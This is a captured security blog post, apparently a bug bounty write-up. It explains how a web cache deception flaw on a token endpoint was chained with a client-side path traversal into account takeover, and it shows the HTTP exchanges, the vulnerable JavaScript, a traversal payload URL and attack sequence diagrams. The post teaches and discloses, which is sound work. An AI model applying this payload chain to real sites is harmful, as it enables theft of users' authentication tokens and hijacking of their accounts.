fetched 2026-12-10 from https://zere.es/posts/cache-deception-cspt-account-takeover/

zere.es - cache deception plus client-side path traversal, to account takeover. Captured as text, tags stripped where the page was HTML. This capture supports the
`CACHE-DESYNC` class file: cache deception chained to a client-side path traversal.

Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover | Zere Zere Cybersecurity Researcher & Bug Hunter HOME CATEGORIES ARCHIVES ABOUT Home Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover Writeup Cancel Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover A Client-Side Path Traversal and a Cache Deception had no impact on their own. Chained together, they led to account takeover. Posted Aug 18, 2025 A burglar winches a tag marked ../ out of a filing cabinet labelled Cache By Jorge Cerezo Dacosta 4 min read Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover Contents Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover Recently, while auditing the main application of a private bug bounty program, I discovered a Client-Side Path Traversal (CSPT) and a Cache Deception vulnerability. Individually, these issues were unexploitable and had no real impact. However, when chained together, I was able to demonstrate Account Takeover . Before diving into the details, if you’re not familiar with these concepts, I highly recommend checking out: For CSPT: Matan Berson’s excellent introduction to CSPT – a thorough explanation of the concept from the basics. My CSPT talk in Spanish – if you speak Spanish, I cover the fundamentals and some practical scenarios here. This great CSPT presentation by Maxence Schmitt For Cache Deception: https://portswigger.net/web-security/web-cache-deception Cache Deception During my initial reconnaissance, I found the following request: 1
2
3
4
5
6
7
 GET /v1/token HTTP / 1.1 
 Host : api.example.com 
 X-Auth-Token : &lt;REDACTED&gt; 
 Accept : application/json 
 Accept-Encoding : gzip, deflate, br 
 1
2
3
4
5
6
7
 HTTP / 1.1 200 OK 
 Content-Type : application/json 
 Cache-Control : no-cache, no-store, must-revalidate 
 X-Cache : Miss from cdn 
 Connection : keep-alive 
 { "token" : "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..." } 
 As the endpoint was returning sensitive data, I decided to test if it was vulnerable to Cache Deception by adding a .css extension: 1
2
3
4
5
6
7
 GET /v1/token.css HTTP / 1.1 
 Host : api.example.com 
 X-Auth-Token : &lt;REDACTED&gt; 
 Accept : application/json 
 Accept-Encoding : gzip, deflate, br 
 1
2
3
4
5
6
7
 HTTP / 1.1 200 OK 
 Content-Type : application/json 
 Cache-Control : max-age=86400, public 
 X-Cache : Hit from cdn 
 Connection : keep-alive 
 { "token" : "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..." } 
 As you can see, the response was identical and was being cached. This showed that the endpoint was indeed vulnerable to Cache Deception. However, it required the X-Auth-Token header, which browsers cannot send automatically when users visit a URL directly. This made the Cache Deception vulnerability unexploitable, as an attacker could not force a victim’s browser to include his authentication token when making the request. Client-Side Path Traversal While reviewing the frontend code, I found the following JavaScript: 1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
 const urlParams = new URLSearchParams ( window . location . search ); 
 const userId = urlParams . get ( ' userId ' ); 
 const apiUrl = `https://api.example.com/v1/users/info/ ${ userId } ` ; 
 fetch ( apiUrl , { 
 method : ' GET ' , 
 headers : { 
 ' X-Auth-Token ' : authToken 
 } 
 }) 
 . then ( response =&gt; response . json ()) 
 . then ( data =&gt; { 
 displayUSERData ( data ); 
 }) 
 . catch ( err =&gt; console . error ( " Error loading user info: " , err )); 
 This shows a classic example of a Client-Side Path Traversal vulnerability. The userId parameter was being directly embedded into the API URL without any validation against path traversal. sequenceDiagram
 participant U as USER
 participant C as BROWSER
 participant A as API
 U-&gt;&gt;C: Visits&lt;br/&gt;https://example.com/profile?userId=104
 C-&gt;&gt;A: GET /v1/users/info/104&lt;br/&gt;X-Auth-Token: [token]
 Note over C,A: Authenticated request
 A-&gt;&gt;C: HTTP/1.1 200 OK&lt;br/&gt;Content-Type: application/json&lt;br/&gt;{"username":"Juan","...}
 Note over A,C: USER data returned
 Note over C: Display: "Welcome Juan"
 Therefore, I could control the path of an authenticated request to the API. But what could I do with this control? I wasn’t able to find any open redirect, nor could I manipulate the body of any API response. On its own, this CSPT was not exploitable. The Chain At that point, I realized: what if I combined both findings? The CSPT vulnerability allows me to control the path of an authenticated API request that includes the X-Auth-Token header, while the Cache Deception issue requires that header to be present in order to cache sensitive data. In other words, what if I used the CSPT to make an authenticated request directly to the cacheable endpoint? To test this, I crafted a CSPT payload that would traverse to the cacheable endpoint: 1
 https://example.com/user?id=../../../v1/token.css
 When a user visits this URL, the JavaScript constructs: 1
 https://api.example.com/v1/users/info/../../../v1/token.css
 Which resolves to: 1
 https://api.example.com/v1/token.css
 The key insight is that this request includes the user’s X-Auth-Token header. So, when the CSPT triggers, it sends an authenticated request to the cacheable endpoint. The API returns the sensitive token data, and the CDN caches the response. Now, when anyone (including unauthenticated users) visits https://api.example.com/v1/token.css , the CDN serves the victim’s cached sensitive data, which includes their token, leading to account takeover. sequenceDiagram
 participant A as ATTACKER
 participant C as VICTIM'S BROWSER
 participant CA as CDN
 participant API as API
 A-&gt;&gt;C: "Click Here"
 Note over A,C: https://example.com/profile?id=&lt;br/&gt;../../token.css
 C-&gt;&gt;CA: GET /v1/token.css&lt;br/&gt;X-Auth-Token: ...
 Note over C,CA: Authenticated request &lt;br/&gt;to cacheable endpoint
 CA-&gt;&gt;API: GET /v1/token.css&lt;br/&gt;X-Auth-Token: ...
 API-&gt;&gt;CA: {"token":"..."}
 Note over API,CA: Sensitive token data
 CA-&gt;&gt;C: {"token":"..."}
 Note over CA,C: Cached sensitive token
 A-&gt;&gt;CA: GET /v1/token.css
 Note over A,CA: Direct cache access&lt;br/&gt;(no auth required)
 CA-&gt;&gt;A: {"token":"..."}
 Note over CA,A: Attacker retrieves victim's cached token
 Conclusion I hope the attack chain was informative and provided new insights into how minor vulnerabilities, when combined, can create significant security risks, showing why it’s crucial to think beyond individual security mechanisms and never ignore seemingly unexploitable findings. In many cases, the most dangerous attacks result from chaining multiple vulnerabilities that appear harmless in isolation. If you have any questions about the attack methodology, technical details, or want to discuss similar findings, feel free to reach out. Security , Bug-Bounty , Web-Security This post is licensed under CC BY 4.0 by the author. Share Jorge Cerezo Dacosta Security researcher and bug hunter from Madrid. I write up some of the bugs I find in bug bounty programs. @j_zere on X HackerOne profile RSS feed Recently Updated Turning JavaScript Error Handling into XSS From a Sanitized Name Field to One-Click Account Takeover Deanonymizing Users at Scale: When Blocking Becomes an Oracle A University Web Audit Cache Deception + CSPT: Turning Non Impactful Findings into Account Takeover Contents More writeups Aug 24, 2026 Turning JavaScript Error Handling into XSS An injection in a comment placed after a throw statement looked unreachable. A hoisted function named Error made it run anyway. May 25, 2026 From a Sanitized Name Field to One-Click Account Takeover A sanitized name field, a 20-character limit and a WAF stood in the way. A chain of bypasses turned it into one-click account takeover. Nov 18, 2025 Deanonymizing Users at Scale: When Blocking Becomes an Oracle Two ordinary features, combined, became an oracle that revealed the phone number of almost any user on a large social platform. - A University Web Audit © 2026 Jorge Cerezo Dacosta . Some rights reserved. Using the Chirpy theme for Jekyll . New content available Update
